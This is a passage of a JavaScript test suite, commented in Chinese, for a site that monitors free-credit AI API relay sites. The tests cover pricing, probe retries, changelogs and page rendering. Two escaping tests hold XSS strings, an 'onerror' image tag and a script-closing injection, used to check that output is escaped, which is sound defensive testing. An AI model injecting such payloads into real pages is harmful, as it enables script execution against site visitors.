  assert.equal(rlKeyRequired.pricingOk, false);
});
test('500 / 超时如实报错，403 留给 merge 判「被 WAF 拦」而不是在这里吞掉', () => {
  assert.equal(rl500.apiOk, false);
  assert.equal(rl500.error, 'HTTP 500');
  assert.equal(rlDown.apiOk, false);
  assert.equal(rlDown.error, 'timeout');
  assert.equal(rlBlocked.apiOk, false);
  assert.equal(rlBlocked.error, 'HTTP 403');
  assert.equal(looksFiltered({ ok: false, status: 403 }), true);
});
test('relay 快照字段集合与 New API 面板完全一致（否则 merge 会漏字段）', () => {
  assert.deepEqual(Object.keys(rlKeyRequired).sort(), Object.keys(blankSnapshot(RL_SITE, {})).sort());
});
test('panel 注册表里有 relay，缺省仍是 newapi', () => {
  assert.equal(PANELS.relay.name, 'probeRelay');
});

console.log('tabitoken：按次计费的 New API 站（model_price，不是倍率）');
/**
 * 2026-08-30 从 tabitoken.com 实测抓到的返回体（status 只留探测会读的字段）。
 * 这个站是「按次计费」的典型：quota_type=1 + model_price，model_ratio 与 completion_ratio 全是 0，
 * 倍率照抄接口就等于在页面上写「免费」，所以这里把 fixedPrice 钉死。
 */
const TB_SITE = {
  id: 'tabitoken',
  name: 'TaBiAI',
  panel: 'newapi',
  statusApi: 'https://tabitoken.com/api/status',
  pricingApi: 'https://tabitoken.com/api/pricing',
  credits: { signup: 100, invite: 20, dailyCheckin: null, approx: false },
};
const TB_STATUS = {
  success: true,
  data: {
    system_name: 'TaBiAI',
    version: 'init-20260817-f880a343',
    register_enabled: true,
    password_register_enabled: false,
    password_login_enabled: true,
    github_oauth: true,
    linuxdo_oauth: false,
    discord_oauth: false,
    telegram_oauth: false,
    wechat_login: false,
    oidc_enabled: false,
    passkey_login: false,
    checkin_enabled: true,
    quota_per_unit: 500000,
    turnstile_check: true,
    price: 7.3,
    announcements: [],
  },
};
const tbModel = (name, price) => ({
  model_name: name,
  quota_type: 1,
  model_ratio: 0,
  model_price: price,
  completion_ratio: 0,
  enable_groups: ['vip', 'default'],
  supported_endpoint_types: ['anthropic', 'openai'],
});
const TB_PRICING = {
  success: true,
  data: [
    tbModel('claude-opus-5-thinking', 0.8),
    tbModel('claude-opus-5', 0.8),
    tbModel('claude-opus-4-8', 0.5),
    tbModel('claude-opus-4-8-thinking', 0.5),
  ],
};
const tb = await probeSite(
  TB_SITE,
  vcFetch({
    'https://tabitoken.com/api/status': { ok: true, status: 200, ms: 431, json: TB_STATUS },
    'https://tabitoken.com/api/pricing': { ok: true, status: 200, ms: 288, json: TB_PRICING },
  }),
);

test('站名 / 版本 / 签到开关 / 登录方式 都按接口原样取到', () => {
  assert.equal(tb.apiOk, true);
  assert.equal(tb.pricingOk, true);
  assert.equal(tb.systemName, 'TaBiAI');
  assert.equal(tb.version, 'init-20260817-f880a343');
  assert.equal(tb.registerOpen, true);
  assert.equal(tb.passwordRegister, false); // 只能 GitHub 授权注册
  assert.equal(tb.checkinEnabled, true);
  assert.deepEqual(tb.loginMethods, ['GitHub', '账号密码']);
  assert.equal(tb.quotaPerUnit, 500000);
  assert.equal(tb.latencyMs, 431);
});
test('接口没给 quota_for_invitee → 邀请额度留 null，不拿 sites.json 的 $20 冒充探测值', () => {
  assert.equal(tb.inviteeBonusUsd, null);
  assert.equal(tb.inviterBonusUsd, null);
  assert.equal(creditPlan(TB_SITE, tb).apiInvite, null);
  assert.deepEqual(auditCredits([TB_SITE], { sites: [tb] }), []); // 拿不到实测值就不该报「不一致」
});
test('注册 $100 + 本页邀请 $20 = 首日 $120，签到金额未公示所以不进合计', () => {
  const p = creditPlan(TB_SITE, tb);
  assert.equal(p.firstDay, 120);
  assert.equal(usd(p.firstDay, p.approx), '$120');
  assert.equal(breakdown(p), '注册 $100 + 本页邀请 $20');
  assert.equal(p.daily, null);
  assert.equal(perDay(p), null);
});
test('4 个模型都是按次计价：fixedPrice 有值，per-1M 单价一律 null', () => {
  assert.equal(tb.models.length, 4);
  const byName = new Map(tb.models.map((m) => [m.name, m]));
  assert.deepEqual([...byName.keys()], ['claude-opus-4-8', 'claude-opus-4-8-thinking', 'claude-opus-5', 'claude-opus-5-thinking']);
  for (const [name, price] of [
    ['claude-opus-5', 0.8],
    ['claude-opus-5-thinking', 0.8],
    ['claude-opus-4-8', 0.5],
    ['claude-opus-4-8-thinking', 0.5],
  ]) {
    const m = byName.get(name);
    assert.equal(m.fixedPrice, price, name);
    assert.equal(m.inputPerMTok, null, name); // ratio 0 换算出的 $0 是假的，必须留空
    assert.equal(m.outputPerMTok, null, name);
    assert.equal(m.ratio, 0, name);
    assert.deepEqual(m.protocols, ['anthropic', 'openai'], name);
    assert.deepEqual(m.groups, ['vip', 'default'], name);
  }
});
test('示例配置的默认模型取版本最新的 opus-5，两个协议都不许退回字母序第一个', () => {
  assert.equal(tb.defaults.claude, 'claude-opus-5');
  // 全站只有 claude-*，OpenAI 协议没有 gpt 系可挑；兜底若用 models[0] 会得到 claude-opus-4-8
  assert.equal(tb.defaults.openai, 'claude-opus-5');
});
test('tabitoken 快照字段集合与面板骨架完全一致', () => {
  assert.deepEqual(Object.keys(tb).sort(), Object.keys(blankSnapshot(TB_SITE, {})).sort());
});

// 只有 /api/pricing 吃了 403（机房 IP 的常见样子），status 照常通
const tbPricingBlocked = await probeSite(
  TB_SITE,
  vcFetch({
    'https://tabitoken.com/api/status': { ok: true, status: 200, ms: 402, json: TB_STATUS },
    'https://tabitoken.com/api/pricing': { ok: false, status: 403, ms: 190, error: 'HTTP 403' },
  }),
);
const TB_OLD = { ...tb, checkedAt: iso(6 * HOUR), online: true, signup: { status: 200, ok: true, ms: 240 } };
const tbMerged = mergeSnapshot({ ...tbPricingBlocked, signup: { status: 200, ok: true, ms: 260 } }, TB_OLD);

test('pricing 被拦时，按次价格沿用旧快照而不是变成空表', () => {
  assert.equal(tbMerged.models.length, 4);
  assert.equal(tbMerged.models[0].name, 'claude-opus-4-8');
  assert.equal(tbMerged.models[0].fixedPrice, 0.5);
  assert.equal(tbMerged.modelsSource, 'cached');
  assert.equal(tbMerged.online, true);
  assert.equal(tbMerged.dataStale, true);
  assert.equal(tbMerged.staleFrom, TB_OLD.checkedAt);
});
test('合并后重算默认模型，仍然是 opus-5（merge 的兜底也不许退回字母序）', () => {
  assert.equal(tbMerged.defaults.claude, 'claude-opus-5');
  assert.equal(tbMerged.defaults.openai, 'claude-opus-5');
});

console.log('工具函数');
test('meaningful 认得空值', () => {
  for (const v of [null, undefined, '', '   ', [], {}, { a: null }]) assert.equal(meaningful(v), false, JSON.stringify(v));
  for (const v of [0, false, 'x', [1], { a: 1 }]) assert.equal(meaningful(v), true, JSON.stringify(v));
});
test('pickPreferred 按数字段比大小，不是字典序', () => {
  const ms = [{ name: 'claude-opus-4-8' }, { name: 'claude-opus-5' }, { name: 'claude-sonnet-4-5' }];
  assert.equal(pickPreferred(ms, /^claude/i), 'claude-opus-5');
  assert.equal(pickPreferred([], /^claude/i), null);
});

console.log('注册页探测（online 有一半靠它，不能被网络抖动带偏）');
// 前两次连接层面失败、第三次才通：本机与 CI 都见过，注册页不该因此判成 HTTP 0
let flakyCalls = 0;
const flakyProbe = await probeUrl('https://example.test/sign-up', {
  backoffMs: 0,
  fetchImpl: async () => {
    flakyCalls += 1;
    if (flakyCalls < 3) throw new Error('connect EADDRNOTAVAIL 198.18.0.5:443');
    return { status: 200, ok: true };
  },
});
// 服务器答话了就是答话了：403 是 looksFiltered 判「被拦而非下线」的依据，不许被重试抹掉
let blockedCalls = 0;
const blockedProbe = await probeUrl('https://example.test/sign-up', {
  backoffMs: 0,
  fetchImpl: async () => {
    blockedCalls += 1;
    return { status: 403, ok: false };
  },
});
let deadCalls = 0;
const deadProbe = await probeUrl('https://example.test/sign-up', {
  backoffMs: 0,
  fetchImpl: async () => {
    deadCalls += 1;
    throw new Error('getaddrinfo ENOTFOUND example.test');
  },
});
const emptyProbe = await probeUrl(null);
// undici 的真实形状：外层只有一句 fetch failed，病因在 cause 里（2026-09-25 起 DoCode 新注册链接就是这样）
const certProbe = await probeUrl('https://example.test/register', {
  backoffMs: 0,
  fetchImpl: async () => {
    const cause = Object.assign(new Error("Hostname/IP does not match certificate's altnames"), { code: 'ERR_TLS_CERT_ALTNAME_INVALID' });
    throw new TypeError('fetch failed', { cause });
  },
});
const HEALTH_YML = await readFile(new URL('../.github/workflows/health.yml', import.meta.url), 'utf8');

test('连接抖动会重试，第三次通了就算通', () => {
  assert.equal(flakyProbe.status, 200);
  assert.equal(flakyProbe.ok, true);
  assert.equal(flakyProbe.attempts, 3);
  assert.equal(flakyCalls, 3);
});
test('HTTP 403 原样返回且不重试，WAF 判定才不会被抹掉', () => {
  assert.equal(blockedProbe.status, 403);
  assert.equal(blockedProbe.ok, false);
  assert.equal(blockedCalls, 1);
  assert.equal(looksFiltered(blockedProbe), true);
});
test('真连不上才报 HTTP 0，且把重试次数用完', () => {
  assert.equal(deadProbe.status, 0);
  assert.equal(deadProbe.ok, false);
  assert.match(deadProbe.error, /ENOTFOUND/);
  assert.equal(deadCalls, 3);
});
test('没有 URL 就不探测', () => {
  // test() 是同步的，异步断言得在外面 await 好再进来
  assert.equal(emptyProbe, null);
});
test('「fetch failed」要带上 err.cause 里的病因：证书对不上和站点挂了得分得清', () => {
  assert.equal(certProbe.status, 0);
  assert.equal(certProbe.error, 'fetch failed (ERR_TLS_CERT_ALTNAME_INVALID)');
  assert.equal(describeFetchError(Object.assign(new Error('aborted'), { name: 'TimeoutError' })), 'timeout');
  assert.equal(describeFetchError(Object.assign(new Error('aborted'), { name: 'AbortError' })), 'timeout');
  assert.equal(describeFetchError(new Error('getaddrinfo ENOTFOUND a.test')), 'getaddrinfo ENOTFOUND a.test');
});
test('巡检的 `npm run check | tee` 必须带 pipefail，否则失败退出码被 tee 吞掉、永远不报警', () => {
  const step = HEALTH_YML.split(/\n\s*- name: /).find((s) => s.includes('npm run check'));
  assert.ok(step, 'health.yml 里找不到跑 npm run check 的那一步');
  assert.match(step, /set -o pipefail[\s\S]*npm run check[^\n]*\| tee/);
});

// ──────────────────────────────────────────────────────────────────────
// 变动日志 / 历史 / 多页渲染
// ──────────────────────────────────────────────────────────────────────

/** 一份最小可用的快照，只带 diff 会看的字段 */
const snap = (over = {}) => ({
  id: 'agentrouter',
  online: true,
  probeBlocked: false,
  registerOpen: true,
  checkinEnabled: true,
  inviteeBonusUsd: 50,
  inviterBonusUsd: 50,
  models: [{ name: 'claude-opus-5', ratio: 1, inputPerMTok: 2, outputPerMTok: 10, protocols: ['Anthropic'] }],
  announcements: [],
  latencyMs: 300,
  checkedAt: iso(0),
  ...over,
});
const SITES_FIXTURE = [{ id: 'agentrouter', name: 'AgentRouter', credits: { signup: 100, invite: 50, dailyCheckin: 25 } }];
const D = (prev, next) => diffSite({ prev, next, site: SITES_FIXTURE[0], at: iso(0) });
const types = (events) => events.map((e) => e.type);

console.log('diff：只报会影响「值不值得注册」的变动');

test('每 6 小时都在动的字段不产生事件（延迟 / 探测时间 / 版本）', () => {
  assert.deepEqual(types(D(snap(), snap({ latencyMs: 999, checkedAt: iso(0), version: 'x' }))), []);
});
test('本次探测被 WAF 拦下时不报掉线：online 是沿用值，不是观测值', () => {
  assert.deepEqual(types(D(snap({ online: true }), snap({ online: false, probeBlocked: true }))), []);
});
test('上次被拦、这次探通了 → 如实报掉线，否则日志里会只有恢复没有掉线', () => {
  const prev = snap({ online: true, probeBlocked: true });
  const next = snap({ online: false, probeBlocked: false });
  assert.deepEqual(types(D(prev, next)), ['offline']);
});
test('掉线与恢复成对出现', () => {
  assert.deepEqual(types(D(snap({ online: false }), snap({ online: true }))), ['online']);
});
test('邀请注册额度变化算 major，邀请他人的奖励只算 minor', () => {
  const e1 = D(snap(), snap({ inviteeBonusUsd: 20 }));
  const e2 = D(snap(), snap({ inviterBonusUsd: 20 }));
  assert.equal(e1[0].type, 'invite_change');
  assert.equal(e1[0].severity, 'major');
  assert.equal(e2[0].type, 'inviter_change');
  assert.equal(e2[0].severity, 'minor');
});
test('接口没给邀请额度（null）不报「$50 → $null」这种假变动', () => {
  assert.deepEqual(types(D(snap(), snap({ inviteeBonusUsd: null }))), []);
});

test('模型上下线与价格变化都要认，按次计费的价格用「/ 次」口径', () => {
  const added = D(snap(), snap({ models: [...snap().models, { name: 'glm-5.3', ratio: 1 }] }));
  const gone = D(snap(), snap({ models: [] }));
  const priced = D(snap(), snap({ models: [{ name: 'claude-opus-5', inputPerMTok: 8, outputPerMTok: 40 }] }));
  assert.deepEqual(types(added), ['models_added']);
  assert.deepEqual(types(gone), ['models_removed']);
  assert.deepEqual(types(priced), ['price_change']);
  assert.match(priced[0].text, /\$2 入 \/ \$10 出（每 1M） → \$8 入 \/ \$40 出（每 1M）/);
  assert.equal(priceLabel({ fixedPrice: 0.3 }), '$0.3 / 次');
});
test('模型一次上十几个时标题不爆：超过 4 个折成「等 N 个」', () => {
  const many = ['a', 'b', 'c', 'd', 'e', 'f'].map((name) => ({ name, ratio: 1 }));
  const e = D(snap({ models: [] }), snap({ models: many }));
  assert.match(e[0].text, /等 6 个/);
});
test('老公告不重复报，新公告截断到 140 字', () => {
  const old = { id: 1, text: '旧公告' };
  const long = { id: 2, text: '啊'.repeat(300) };
  assert.deepEqual(types(D(snap({ announcements: [old] }), snap({ announcements: [old] }))), []);
  const e = D(snap({ announcements: [old] }), snap({ announcements: [old, long] }));
  assert.deepEqual(types(e), ['announcement']);
  assert.ok(e[0].text.length <= 140 + 'AgentRouter 发了公告：'.length);
});
test('新站按 sites.json 的额度口径记一条收录事件，移除站点也记一条', () => {
  const added = diffSnapshots({ sites: [] }, { generatedAt: iso(0), sites: [snap()] }, SITES_FIXTURE);
  assert.deepEqual(types(added), ['site_added']);
  assert.equal(added[0].text, '新收录 AgentRouter：注册送 $100，邀请再加 $50，每日签到 $25');
  const removed = diffSnapshots({ sites: [snap()] }, { generatedAt: iso(0), sites: [] }, SITES_FIXTURE);
  assert.deepEqual(types(removed), ['site_removed']);
});
test('majorOnly 只放行值得发 Release 的类型', () => {
  const mixed = [...D(snap(), snap({ inviterBonusUsd: 20 })), ...D(snap(), snap({ inviteeBonusUsd: 20 }))];
  assert.deepEqual(types(majorOnly(mixed)), ['invite_change']);
});

console.log('history：可用性时间序列');

const DAY = 24 * HOUR;
const liveAt = (msAgo, over = {}) => ({
  generatedAt: iso(msAgo),
  sites: [{ id: 'agentrouter', online: true, probeBlocked: false, models: [{ name: 'm' }], latencyMs: 300, ...over }],
});
/** 6 小时一个点，攒 n 个 */
const seed = (n, over = () => ({})) => {
  let h = EMPTY_HISTORY;
  for (let i = n - 1; i >= 0; i -= 1) h = appendSample(h, liveAt(i * 6 * HOUR, over(i))).history;
  return h;
};

test('样本只留判断可用性必需的字段，被拦要如实标注', () => {
  const s = compact(liveAt(0, { online: true, probeBlocked: true }));
  assert.deepEqual(Object.keys(s.sites.agentrouter).sort(), ['blocked', 'latency', 'models', 'up']);
  assert.equal(s.sites.agentrouter.blocked, true);
});
test('同一个 generatedAt 只留一条：CI 重跑不该在历史里留重复点', () => {
  // 时间戳只取一次：liveAt(0) 调两次会差 1ms，那测的就不是「同一个 generatedAt」了，
  // 恰好跨过毫秒边界时这条会随机挂（实测约 5% 的运行），CI 的自动刷新会跟着变红
  const sample = liveAt(0);
  const one = appendSample(EMPTY_HISTORY, sample);
  const again = appendSample(one.history, sample);
  assert.equal(one.added, true);
  assert.equal(again.added, false);
  assert.equal(again.history.samples.length, 1);
});
test('样本按时间升序存，且按上限截断', () => {
  const h = seed(5);
  const ats = h.samples.map((s) => s.at);
  assert.deepEqual(ats, [...ats].sort());
  assert.equal(appendSample(seed(3), liveAt(0), { limit: 2 }).history.samples.length, 2);
});
test('样本不足一天（< 4 个点）时不给可用性百分比，页面据此说「样本还不够」', () => {
  assert.equal(uptime(seed(3), 'agentrouter', 7).enough, false);
  assert.equal(uptime(seed(8), 'agentrouter', 7).enough, true);
  assert.equal(uptime(seed(8), 'agentrouter', 7).percent, 100);
});
test('被拦的样本单独计数，不从在线数里扣', () => {
  const h = seed(8, (i) => (i < 2 ? { probeBlocked: true } : {}));
  const u = uptime(h, 'agentrouter', 7);
  assert.equal(u.blocked, 2);
  assert.equal(u.up, 8);
});
test('没有样本的那天 total = 0，状态页画成空档而不是掉线', () => {
  const days = byDay(appendSample(EMPTY_HISTORY, liveAt(3 * DAY)).history, 'agentrouter', 7);
  assert.equal(days.length, 7);
  assert.equal(days.filter((d) => d.total === 0).length, 6);
  assert.equal(days.filter((d) => d.total > 0)[0].ratio, 1);
});
test('没这个站的历史时不报错，返回空口径', () => {
  const u = uptime(seed(8), 'not-exists', 7);
  assert.deepEqual([u.total, u.ratio, u.percent, u.enough], [0, null, null, false]);
  assert.deepEqual(coverage(EMPTY_HISTORY), { samples: 0, from: null, to: null, days: 0 });
});

console.log('ciBaseline：变动日志只认 CI 的观测，本地提交的快照造不出假消息');

// 2026-09-30 的真实经过：本地探测 t.me 失败，Conduit 以 online=false 进了 HEAD 的 live.json，
// 而 CI 的历史样本里还没有它
const CONDUIT = { id: 'conduit', name: 'Conduit', credits: { signup: 500, invite: null, dailyCheckin: null } };
const BASE_SITES = [SITES_FIXTURE[0], CONDUIT];
const CI_HISTORY = appendSample(EMPTY_HISTORY, { generatedAt: iso(6 * HOUR), sites: [snap()] }).history;
const LOCAL_HEAD = { generatedAt: iso(6 * HOUR), sites: [snap(), snap({ id: 'conduit', online: false })] };
const CI_NEXT = { generatedAt: iso(0), sites: [snap(), snap({ id: 'conduit' })] };

test('本地提交进 HEAD 的新站：照记「新收录」并发 Release，不报「恢复在线」', () => {
  assert.deepEqual(types(diffSnapshots(LOCAL_HEAD, CI_NEXT, BASE_SITES)), ['online'], '修复前：只有一条假的恢复在线');
  const events = diffSnapshots(ciBaseline(LOCAL_HEAD, CI_HISTORY), CI_NEXT, BASE_SITES);
  assert.deepEqual(types(events), ['site_added']);
  assert.equal(events[0].text, '新收录 Conduit：注册送 $500');
  assert.deepEqual(types(majorOnly(events)), ['site_added']);
});
test('本地网络探不到、CI 一直探得到的站（09-23 的 Matrix）：不报掉线也不报恢复', () => {
  const head = { generatedAt: iso(6 * HOUR), sites: [snap({ online: false })] };
  const next = { generatedAt: iso(0), sites: [snap()] };
  assert.deepEqual(types(diffSnapshots(head, next, SITES_FIXTURE)), ['online'], '修复前：假的恢复在线');
  assert.deepEqual(types(diffSnapshots(ciBaseline(head, CI_HISTORY), next, SITES_FIXTURE)), []);
});
test('CI 自己观测到的掉线与恢复照报：换了基线口径，真变化不能被吞', () => {
  const head = { generatedAt: iso(6 * HOUR), sites: [snap()] };
  const down = { generatedAt: iso(3 * HOUR), sites: [snap({ online: false })] };
  assert.deepEqual(types(diffSnapshots(ciBaseline(head, CI_HISTORY), down, SITES_FIXTURE)), ['offline']);
  // 上一个 CI 样本是掉线，这次探通了 → 报恢复，哪怕 HEAD 里本地快照写的是在线
  const downHistory = appendSample(CI_HISTORY, down).history;
  const next = { generatedAt: iso(0), sites: [snap()] };
  assert.deepEqual(types(diffSnapshots(ciBaseline(head, downHistory), next, SITES_FIXTURE)), ['online']);
});
test('内容字段与「移除收录」照旧和 HEAD 快照比，不受基线影响', () => {
  const head = { generatedAt: iso(6 * HOUR), sites: [snap()] };
  const invite = { generatedAt: iso(0), sites: [snap({ inviteeBonusUsd: 20 })] };
  assert.deepEqual(types(diffSnapshots(ciBaseline(head, CI_HISTORY), invite, SITES_FIXTURE)), ['invite_change']);
  const gone = { generatedAt: iso(0), sites: [] };
  assert.deepEqual(types(diffSnapshots(ciBaseline(head, CI_HISTORY), gone, SITES_FIXTURE)), ['site_removed']);
});
test('还没有任何历史样本（首次运行）时原样比，不把所有站都当成新站', () => {
  assert.equal(ciBaseline(LOCAL_HEAD, EMPTY_HISTORY), LOCAL_HEAD);
  assert.equal(ciBaseline(null, CI_HISTORY), null);
});

console.log('changelog / Atom：订阅出口');

const META = {
  title: 'AI Coding 福利站导航',
  tagline: '免费额度合集',
  keywords: ['claude code'],
  repoUrl: 'https://github.com/panxunying/ai-coding-welfare',
  pagesUrl: 'https://panxunying.github.io/ai-coding-welfare/',
};
const EVENTS = [
  { at: '2026-08-30T08:56:00.000Z', siteId: 'rawchat', type: 'online', severity: 'major', text: 'RawChat 恢复在线' },
  { at: '2026-08-30T10:21:00.000Z', siteId: 'gorouter', type: 'site_added', severity: 'major', text: '新收录 GoRouter' },
  { at: '2026-08-26T11:42:00.000Z', siteId: 'agentrouter', type: 'price_change', severity: 'major', text: '价格变了 <b>' },
];
const GROUPS = groupByDay(EVENTS);

test('按天分组：天倒序、天内也倒序', () => {
  assert.deepEqual(GROUPS.map((g) => g.date), ['2026-08-30', '2026-08-26']);
  assert.deepEqual(GROUPS[0].events.map((e) => e.siteId), ['gorouter', 'rawchat']);
  assert.equal(GROUPS[0].updated, '2026-08-30T10:21:00.000Z');
});
test('Atom 一天一条 entry，不是一条事件一条推送（6 小时一次会淹掉订阅者）', () => {
  const xml = renderAtom({ meta: META, groups: GROUPS, updated: EVENTS[1].at });
  assert.equal(xml.match(/<entry>/g).length, 2);
  assert.match(xml, /<title>2026-08-30 · 2 项变动<\/title>/);
  assert.match(xml, /<id>tag:panxunying\.github\.io,2026-08-30:changelog<\/id>/);
});
test('Atom 正文里的 HTML 必须转义，否则 feed 是坏的 XML', () => {
  const xml = renderAtom({ meta: META, groups: GROUPS, updated: EVENTS[1].at });
  assert.ok(!/<b>/.test(xml));
  assert.match(xml, /&lt;b&gt;/);
});
test('空日志也能生成合法 feed', () => {
  const xml = renderAtom({ meta: META, groups: [], updated: null });
  assert.match(xml, /<feed xmlns="http:\/\/www\.w3\.org\/2005\/Atom">/);
  assert.ok(!/<entry>/.test(xml));
});
test('Release 标题一句话概括，多条时带「另有 N 项」', () => {
  assert.equal(summarize([EVENTS[1]]), '新收录 GoRouter');
  assert.match(summarize(EVENTS), /（另有 2 项变动）$/);
  assert.equal(summarize([]), '没有变动');
  assert.equal(icon('offline'), '🔴');
  assert.equal(icon('unknown_type'), '·');
});

console.log('落地页：按次 vs 按量折算、结构化数据、转义');

const SITE = {
  id: 'demo',
  name: 'Demo 站',
  subtitle: '注册送额度的示例站',
  signupUrl: 'https://demo.test/register?aff=abc',
  recommended: true,
  tags: ['GitHub 登录'],
  credits: { signup: 100, invite: 20 },
  endpoints: { anthropic: 'https://demo.test', openai: 'https://demo.test/v1' },
  highlights: ['额度大方'],
  caveats: ['规则随时变'],
};
const FIXED_SNAP = {
  id: 'demo',
  online: true,
  probeBlocked: false,
  checkedAt: iso(0),
  models: [
    { name: 'claude-opus-5', fixedPrice: 0.3, protocols: ['Anthropic'] },
    { name: 'claude-haiku', fixedPrice: 0.1, protocols: ['Anthropic'] },
  ],
  defaults: { claude: 'claude-opus-5', openai: 'gpt-5.6' },
};
const TOKEN_SNAP = {
  ...FIXED_SNAP,
  models: [{ name: 'claude-opus-5', ratio: 1, inputPerMTok: 2, outputPerMTok: 10, protocols: ['Anthropic'] }],
};
const LIVE = { generatedAt: iso(0), sites: [FIXED_SNAP] };
const HIST = seed(8);
/** 把页面里的所有 JSON-LD 抠出来解析：坏掉的结构化数据在浏览器里是静默失效的 */
const jsonLd = (html) =>
  [...html.matchAll(/<script type="application\/ld\+json">([\s\S]*?)<\/script>/g)].map((m) => JSON.parse(m[1]));

test('按次计费用站内单价折算，按量计费按 15k 入 / 2k 出折算，两者落到同一个单位', () => {
  const fixed = estimateTurns(SITE, FIXED_SNAP);
  const token = estimateTurns(SITE, TOKEN_SNAP);
  // 首日 $120：按次挑最便宜的 $0.1 → 1200 次；按量 (2×15000 + 10×2000)/1M = $0.05 → 2400 次
  assert.deepEqual([fixed.billing, fixed.per, fixed.turns], ['按次', 0.1, 1200]);
  assert.deepEqual([token.billing, token.per, token.turns], ['按量', 0.05, 2400]);
});
test('积分站没有公开换算，不参与折算（宁可留空也不编数字）', () => {
  assert.equal(estimateTurns({ ...SITE, credits: { invite: 600, unit: 'point' } }, TOKEN_SNAP), null);
  assert.equal(estimateTurns(SITE, { ...FIXED_SNAP, models: [] }), null);
});

test('每一页的 JSON-LD 都必须是合法 JSON，且带面包屑', () => {
  const pages = [
    renderSitePage({ meta: META, site: SITE, snap: FIXED_SNAP, live: LIVE, css: '', history: HIST, siblings: [] }),
    renderComparePage({ meta: META, sites: [SITE], live: LIVE, css: '' }),
    renderStatusPage({ meta: META, sites: [SITE], live: LIVE, css: '', history: HIST }),
    renderChangelogPage({ meta: META, groups: GROUPS, live: LIVE, css: '' }),
    renderHtml({ meta: META, sites: [SITE], live: LIVE, css: '', groups: GROUPS, history: HIST }),
  ];
  for (const html of pages) {
    const blobs = jsonLd(html);
    assert.ok(blobs.length, 'JSON-LD 缺失');
    assert.match(html, /<link rel="canonical"/);
    assert.match(html, /rel="alternate" type="application\/atom\+xml"/);
  }
  const types = jsonLd(pages[0])[0].map((x) => x['@type']);
  assert.deepEqual(types, ['BreadcrumbList', 'FAQPage']);
});
const OG_PNG = await readFile(new URL('../docs/assets/og.png', import.meta.url));
test('每一页都带分享卡片与 favicon：声明了 summary_large_image 就得真给图，图得是 1200×630', () => {
  const pages = [
    renderSitePage({ meta: META, site: SITE, snap: FIXED_SNAP, live: LIVE, css: '', history: HIST, siblings: [] }),
    renderComparePage({ meta: META, sites: [SITE], live: LIVE, css: '' }),
    renderStatusPage({ meta: META, sites: [SITE], live: LIVE, css: '', history: HIST }),
    renderChangelogPage({ meta: META, groups: GROUPS, live: LIVE, css: '' }),
    renderHtml({ meta: META, sites: [SITE], live: LIVE, css: '', groups: GROUPS, history: HIST }),
  ];
  const image = `${META.pagesUrl}assets/og.png`;
  for (const html of pages) {
    assert.ok(html.includes(`<meta property="og:image" content="${image}">`));
    assert.ok(html.includes(`<meta name="twitter:image" content="${image}">`));
    assert.match(html, /<meta property="og:locale" content="zh_CN">/);
    assert.match(html, /<link rel="icon" href="data:image\/svg\+xml,%3Csvg/);
  }
  // PNG 头：8 字节签名 + IHDR，宽高是第 16–23 字节的两个大端 uint32
  assert.equal(OG_PNG.subarray(1, 4).toString('latin1'), 'PNG');
  assert.deepEqual([OG_PNG.readUInt32BE(16), OG_PNG.readUInt32BE(20)], [1200, 630]);
  assert.ok(OG_PNG.length < 300_000, '分享图太大，部分平台（WhatsApp 等）会不显示预览');
  for (const l of LANGUAGES) assert.match(l.og, /^[a-z]{2}_[A-Z]{2}$/, `${l.id} 的 og:locale 格式不对`);
});
test('数据里的 HTML / 引号不许原样进页面（sites.json 是手工维护的，迟早会有尖括号）', () => {
  const evil = { ...SITE, name: '<img src=x onerror=alert(1)>', subtitle: '带"引号"的副标题' };
  const html = renderSitePage({ meta: META, site: evil, snap: FIXED_SNAP, live: LIVE, css: '', history: HIST, siblings: [] });
  assert.ok(!/<img src=x/.test(html));
  assert.match(html, /&lt;img src=x/);
});
test('JSON-LD 里的 </script> 要被打断，否则脚本块提前闭合、整页结构化数据失效', () => {
  const evil = { ...SITE, subtitle: '收工 </script><script>alert(1)</script>' };
  const html = renderSitePage({ meta: META, site: evil, snap: FIXED_SNAP, live: LIVE, css: '', history: HIST, siblings: [] });
  const ld = html.slice(html.indexOf('application/ld+json'), html.indexOf('</script>', html.indexOf('application/ld+json')));
  assert.ok(!ld.includes('</script>'));
  assert.equal(jsonLd(html).length, 1);
});
test('站点详情页给得出可复制的两套配置，Anthropic 的 Base URL 不带 /v1', () => {
  const html = renderSitePage({ meta: META, site: SITE, snap: FIXED_SNAP, live: LIVE, css: '', history: HIST, siblings: [] });
  // 代码块是写在 HTML 里的，双引号已经被转义成 &quot;，这里按渲染后的样子断言
  assert.match(html, /export ANTHROPIC_BASE_URL=&quot;https:\/\/demo\.test&quot;\n/);
  assert.match(html, /export ANTHROPIC_MODEL=&quot;claude-opus-5&quot;/);
  assert.match(html, /base_url = &quot;https:\/\/demo\.test\/v1&quot;/);
  assert.match(html, /wire_api = &quot;chat&quot;/);
  assert.equal(html.match(/<button class="copy"/g).length, 2);
});
test('状态页把「没样本」和「掉线」画成两种格子', () => {
  const sparse = appendSample(EMPTY_HISTORY, liveAt(2 * DAY, { id: 'demo' })).history;
  const html = renderStatusPage({ meta: META, sites: [SITE], live: LIVE, css: '', history: sparse });
  assert.match(html, /class="bar nodata"/);
});
test('首页把 6 个站点写进 ItemList，每项指向自己的详情页', () => {
  const html = renderHtml({ meta: META, sites: [SITE], live: LIVE, css: '', groups: GROUPS, history: HIST });
  const list = jsonLd(html)[0].find((x) => x['@type'] === 'ItemList');
  assert.equal(list.numberOfItems, 1);
  assert.equal(list.itemListElement[0].url, `${META.pagesUrl}sites/demo/`);
  assert.match(html, /href="sites\/demo\/"/);
});

console.log('停注：站点还在跑但不收新用户，页面不许继续吆喝额度');

const SHUT_SNAP = { ...FIXED_SNAP, registerOpen: false, passwordRegister: false, loginMethods: ['GitHub'] };
const OAUTH_SNAP = { ...FIXED_SNAP, registerOpen: true, passwordRegister: false, loginMethods: ['GitHub', '账号密码'] };
const OPEN_SNAP = { ...FIXED_SNAP, registerOpen: true, passwordRegister: true, loginMethods: ['GitHub', '账号密码'] };

test('总闸关了是「暂停注册」，只关邮箱注册是「仅 GitHub 注册」，两者不能混为一谈', () => {
  assert.equal(signupRoute(SHUT_SNAP).state, 'closed');
  assert.equal(signupRoute(OAUTH_SNAP).state, 'oauth');
  assert.equal(signupRoute(OAUTH_SNAP).short, '仅 GitHub 注册');
  assert.equal(signupRoute(OPEN_SNAP).state, 'open');
  // 账号密码不是 OAuth 通道，不能出现在「仅 X 注册」里
  assert.deepEqual(signupRoute(OAUTH_SNAP).oauth, ['GitHub']);
});
test('接口没给 register_enabled（旧版面板）就什么都不声称', () => {
